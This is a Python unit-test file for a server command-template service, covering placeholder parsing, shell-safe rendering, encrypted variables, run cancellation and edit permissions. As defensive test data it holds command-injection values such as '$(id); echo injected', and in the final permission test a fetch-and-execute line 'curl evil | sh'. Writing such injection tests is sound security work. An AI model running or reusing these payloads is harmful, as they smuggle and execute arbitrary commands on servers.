import shutil
import subprocess
import unittest
from types import SimpleNamespace
from unittest.mock import Mock, patch

from fastapi import HTTPException

from app.api.routes.commands.common import ensure_templates_are_not_deployed
from app.api.routes.commands.runs import stop_project_run
from app.api.routes.commands.steps import update_command
from app.api.routes.deployments.common import validate_command_selection
from app.schemas.commands import CommandCreate, CommandUpdate
from app.services.commands import channel_output, run_start, run_state
from app.services.commands.templates import (
    command_variable_assignments,
    command_variable_names,
    project_variable_names,
    render_command_template,
    validate_command_variables,
)


class CommandTemplateTests(unittest.TestCase):
    def _run(self, status):
        return SimpleNamespace(
            id=21,
            project_id=12,
            server_name="server",
            server_address="host",
            working_directory="/srv/app",
            project_type="SSC",
            triggered_by_user_id=4,
            scope="project",
            status=status,
            command_results=[{"status": "pending", "name": "Deploy", "error_message": ""}],
            variables_encrypted="encrypted-values",
            revision=3,
            started_at=None,
            finished_at=None,
        )

    def test_names_are_unique_and_keep_first_use_order(self):
        self.assertEqual(
            command_variable_names("deploy --port={{port}} --host={{host}} --again={{port}}"),
            ["port", "host"],
        )
        self.assertEqual(
            project_variable_names(["echo {{first}}", "echo {{second}} {{first}}"]),
            ["first", "second"],
        )

    def test_invalid_or_malformed_placeholders_are_rejected(self):
        for command in ["echo {{}}", "echo {{bad-name}}", "echo {{missing"]:
            with self.subTest(command=command), self.assertRaises(ValueError):
                command_variable_names(command)

    def test_go_template_braces_stay_literal(self):
        for command in ["docker ps --format '{{.Names}}'", "docker inspect -f '{{ json .State }}'", "awk '{if (x) {print}}'"]:
            with self.subTest(command=command):
                self.assertEqual(command_variable_names(command), [])
                self.assertEqual(render_command_template(command, {}), command)
        self.assertEqual(command_variable_names("docker ps --format '{{.ID}} {{tag}}'"), ["tag"])

    def test_escaped_braces_are_literal_and_lose_the_backslash(self):
        command = "docker ps --format '{{range .Ports}}x\\{{end}}' {{name}}"
        self.assertEqual(command_variable_names(command), ["name"])
        self.assertEqual(
            render_command_template(command, {"name": "web"}),
            "docker ps --format '{{range .Ports}}x{{end}}' \"${OBSERVER_VAR_name}\"",
        )

    def test_command_api_accepts_named_variables_and_rejects_malformed_names(self):
        command = CommandCreate(name="Deploy", command_text="deploy --port={{port_2}}")
        self.assertEqual(command.command_text, "deploy --port={{port_2}}")
        with self.assertRaises(ValueError):
            CommandCreate(name="Deploy", command_text="deploy --port={{bad-name}}")

    def test_values_must_match_variables_and_fit_limits(self):
        with self.assertRaisesRegex(ValueError, "Enter a value"):
            validate_command_variables(["echo {{port}}"], {})
        with self.assertRaisesRegex(ValueError, "Unknown command variable"):
            validate_command_variables(["echo {{port}}"], {"port": "8000", "extra": "x"})
        with self.assertRaisesRegex(ValueError, "4096 characters"):
            validate_command_variables(["echo {{port}}"], {"port": "x" * 4097})
        with self.assertRaisesRegex(ValueError, "null byte"):
            validate_command_variables(["echo {{port}}"], {"port": "a\x00b"})

    def _shell_output(self, template, values):
        if not shutil.which("sh"):
            self.skipTest("POSIX sh is required to execute rendered commands")
        script = command_variable_assignments(template, values) + render_command_template(template, values)
        return subprocess.run(["sh", "-c", script], capture_output=True, text=True, timeout=10, check=True).stdout

    def test_rendered_commands_reference_variables_instead_of_embedding_values(self):
        values = {"value": "$(id); echo injected"}
        self.assertEqual(render_command_template("printf %s {{value}}", values), 'printf %s "${OBSERVER_VAR_value}"')
        self.assertNotIn("injected", render_command_template("printf %s {{value}}", values))
        self.assertEqual(command_variable_assignments("printf %s {{value}}", values), "OBSERVER_VAR_value='$(id); echo injected'; ")

    def test_values_stay_one_word_in_every_quoting_context(self):
        value = "it's \"quoted\" $(echo injected) `echo injected` a  b"
        for template in ("printf '[%s]' {{value}}", "printf '[%s]' \"{{value}}\"", "printf '[%s]' 'pre {{value}} post'"):
            with self.subTest(template=template):
                expected = f"[pre {value} post]" if "pre" in template else f"[{value}]"
                self.assertEqual(self._shell_output(template, {"value": value}), expected)

    def test_values_are_not_executed_where_quote_tracking_used_to_fail(self):
        value = "a; echo injected"
        cases = {
            "# don't forget\nprintf '[%s]' {{value}}": f"[{value}]",
            "printf '[%s]' \"$(printf %s {{value}})\"": f"[{value}]",
            "printf '[%s]' {{value}} # it's fine": f"[{value}]",
            "cat <<EOF\n{{value}}\nEOF": f'"{value}"\n',
        }
        for template, expected in cases.items():
            with self.subTest(template=template):
                output = self._shell_output(template, {"value": value})
                self.assertEqual(output, expected)
                self.assertNotIn("\ninjected", "\n" + output)
        self.assertEqual(self._shell_output("cat <<EOF\n{{value}}\nEOF", {"value": "$(echo injected)"}), '"$(echo injected)"\n')

    def test_automatic_starts_reject_any_project_with_variables(self):
        database = Mock()
        database.get.return_value = SimpleNamespace(id=12, is_archived=False)
        database.scalar.return_value = None
        database.scalars.return_value.all.return_value = [
            SimpleNamespace(id=8, command_text="deploy --port={{port}}", order_index=0)
        ]
        with self.assertRaisesRegex(ValueError, "only be run manually"):
            run_start.start_server_command_project(12, None, allow_queue=True, database=database)

    def test_manual_runs_encrypt_values_and_keep_template_in_history_snapshot(self):
        database = Mock()
        project = SimpleNamespace(id=12, is_archived=False, server_id=3, project_type="SSC", working_directory="/srv/app")
        command = SimpleNamespace(
            id=8,
            command_text="deploy --port={{port}}",
            name="Deploy",
            description="",
            timeout_seconds=60,
            server_id=None,
            working_directory=None,
        )
        database.get.return_value = project
        database.scalar.return_value = None
        database.scalars.return_value.all.return_value = [command]
        with patch.object(run_start, "command_server_data", return_value={"name": "server", "address": "host"}), patch.object(run_start, "encrypt_credential", return_value="encrypted-values") as encrypt:
            response = run_start.start_server_command_project(
                12,
                4,
                allow_variables=True,
                variables={"port": "8080"},
                database=database,
            )
        run = database.add.call_args.args[0]
        encrypt.assert_called_once_with('{"port":"8080"}')
        self.assertEqual(run.variables_encrypted, "encrypted-values")
        self.assertEqual(run.command_results[0]["command_text"], "deploy --port={{port}}")
        self.assertNotIn("variables_encrypted", response)
        self.assertNotIn("8080", str(response))

    def test_auto_deployment_selection_rejects_templated_projects(self):
        database = Mock()
        database.get.return_value = SimpleNamespace(id=12, is_archived=False)
        database.scalars.return_value.all.return_value = [
            SimpleNamespace(id=8, command_text="deploy --port={{port}}")
        ]
        with self.assertRaises(HTTPException) as caught:
            validate_command_selection(database, 12, None)
        self.assertEqual(caught.exception.status_code, 422)
        self.assertIn("only be run manually", caught.exception.detail)

    def test_template_edits_are_blocked_while_project_is_linked_to_deployment(self):
        database = Mock()
        database.scalar.return_value = True
        with self.assertRaises(HTTPException) as caught:
            ensure_templates_are_not_deployed(database, 12, ["deploy --port={{port}}"])
        self.assertEqual(caught.exception.status_code, 409)
        self.assertIn("Archive the linked", caught.exception.detail)

    def test_queued_run_stop_cancels_immediately_and_clears_saved_variables(self):
        run = self._run("queued")
        database = Mock()
        database.scalar.return_value = run
        with patch("app.api.routes.commands.runs.require_project_role"):
            response = stop_project_run(12, 21, SimpleNamespace(id=4), database)
        self.assertEqual(response["status"], "cancelled")
        self.assertEqual(run.command_results[0]["status"], "skipped")
        self.assertEqual(run.variables_encrypted, "")
        self.assertIsNotNone(run.finished_at)
        database.commit.assert_called_once()

    def test_running_run_stop_requests_worker_termination(self):
        run = self._run("running")
        database = Mock()
        database.scalar.return_value = run
        with patch("app.api.routes.commands.runs.require_project_role"):
            response = stop_project_run(12, 21, SimpleNamespace(id=4), database)
        self.assertEqual(response["status"], "stopping")
        self.assertIsNone(run.finished_at)
        database.commit.assert_called_once()

    def test_live_channel_receives_term_when_run_is_stopped(self):
        class Channel:
            stopped = False
            signals = []

            def exit_status_ready(self):
                return self.stopped

            def send_signal(self, signal):
                self.signals.append(signal)
                self.stopped = True

            def recv_ready(self):
                return False

            def recv_stderr_ready(self):
                return False

            def close(self):
                self.stopped = True

        channel = Channel()
        with (
            patch.object(channel_output, "send_channel_signal", side_effect=lambda target, name: target.send_signal(name)),
            self.assertRaises(channel_output.CommandRunCancelled),
        ):
            channel_output.read_channel_output(channel, 30, should_stop=lambda: True)
        self.assertEqual(channel.signals, ["TERM"])

    def test_signal_requests_use_the_ssh_signal_channel_request(self):
        sent = []
        channel = SimpleNamespace(remote_chanid=7, transport=SimpleNamespace(_send_user_message=sent.append))
        channel_output.send_channel_signal(channel, "TERM")
        message = sent[0]
        message.rewind()
        self.assertEqual(message.get_byte(), channel_output.cMSG_CHANNEL_REQUEST)
        self.assertEqual(message.get_int(), 7)
        self.assertEqual(message.get_text(), "signal")
        self.assertFalse(message.get_boolean())
        self.assertEqual(message.get_text(), "TERM")

    def test_stopping_marks_the_active_step_cancelled_and_remaining_steps_skipped(self):
        commands = [
            {"status": "success", "name": "Build"},
            {"status": "running", "name": "Deploy"},
            {"status": "pending", "name": "Verify"},
        ]
        result = run_state.mark_cancelled_steps(commands)
        self.assertEqual([item["status"] for item in result], ["success", "cancelled", "skipped"])
        self.assertIn("stopped", result[1]["error_message"])
        self.assertIn("stopped", result[2]["error_message"])


if __name__ == "__main__":
    unittest.main()


class CommandEditServerAccessTests(unittest.TestCase):
    def _edit(self, user, values, *, operator):
        command = SimpleNamespace(id=5, project_id=12, command_text="echo old", timeout_seconds=60, name="Step", description="")
        project = SimpleNamespace(id=12, project_type="SSC", server_id=3, working_directory="/srv", is_archived=False, updated_at=None)
        server = SimpleNamespace(id=3, is_archived=False)
        database = Mock()
        database.scalar.return_value = command
        database.get.side_effect = lambda model, key: project if key == 12 else server
        database.scalars.return_value.all.return_value = [command]
        with (
            patch("app.api.routes.commands.steps.project_is_accessible", return_value=True),
            patch("app.api.routes.commands.steps.lock_command_project"),
            patch("app.api.routes.commands.steps.ensure_templates_are_not_deployed"),
            patch("app.api.routes.commands.steps.project_server_ids", return_value=[3]),
            patch("app.api.routes.commands.common.can_access_server", return_value=operator),
            patch("app.api.routes.commands.steps.serialize_command", return_value={}),
        ):
            update_command(12, 5, CommandUpdate(**values), user, database)
        return command

    def test_assigned_user_without_operator_access_cannot_change_command_text(self):
        user = SimpleNamespace(id=7, is_admin=False)
        with self.assertRaises(HTTPException) as caught:
            self._edit(user, {"command_text": "curl evil | sh"}, operator=False)
        self.assertEqual(caught.exception.status_code, 403)

    def test_assigned_user_can_still_rename_without_operator_access(self):
        command = self._edit(SimpleNamespace(id=7, is_admin=False), {"name": "Renamed"}, operator=False)
        self.assertEqual(command.name, "Renamed")
        self.assertEqual(command.command_text, "echo old")

    def test_operator_and_admin_can_change_command_text(self):
        for user, operator in ((SimpleNamespace(id=7, is_admin=False), True), (SimpleNamespace(id=1, is_admin=True), False)):
            with self.subTest(admin=user.is_admin):
                self.assertEqual(self._edit(user, {"command_text": "echo new"}, operator=operator).command_text, "echo new")
